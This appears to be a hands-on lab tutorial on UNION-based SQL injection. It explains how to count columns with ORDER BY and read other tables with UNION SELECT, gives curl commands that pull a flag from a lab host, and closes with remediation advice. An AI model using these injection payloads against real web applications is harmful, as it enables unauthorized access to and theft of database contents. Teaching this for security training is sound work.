# SQL Injection (Advanced)

## Concept: the query behind the search

    SELECT * FROM products WHERE id='INPUT'

Injection is identical in spirit to the login room, but now you will *read other tables* instead of just bypassing a check.

## Concept: find the column count with ORDER BY

`ORDER BY N` sorts by column number N. If N is bigger than the number of columns, the database errors — so you can count columns by trial:

    id=1 ORDER BY 1   (ok)
    id=1 ORDER BY 2   (ok)
    id=1 ORDER BY 3   (ok)
    id=1 ORDER BY 4   (error!)  -> the query has 3 columns

## Concept: UNION SELECT

`UNION` appends the rows of a second SELECT to the first. Both selects must return the same number of columns. That is why you counted them first:

    id=1 UNION SELECT 1,title,flag_value FROM page_flags

The products table has 3 columns, so the union supplies 3 values. Column 2 shows up where `title` would be; column 3 where the price would be.

## Exercise

1. Probe: `curl http://10.10.20.14/products?id=1`
2. Count columns with `ORDER BY` (hint: it is 3).
3. Extract the flag:
   ```
   curl "http://10.10.20.14/products?id=1 UNION SELECT 1,title,flag_value FROM page_flags"
   ```

## Remediation

- Prepared statements with bound parameters — everywhere, including ORDER BY and identifiers (whitelist them).
- Least-privilege database accounts.
- Filter/block UNION in the ORM or via parameterization.

## Recap

- ORDER BY reveals the column count.
- UNION appends rows from another SELECT of matching width.
- Sensitive data in the database is reachable when input becomes SQL.
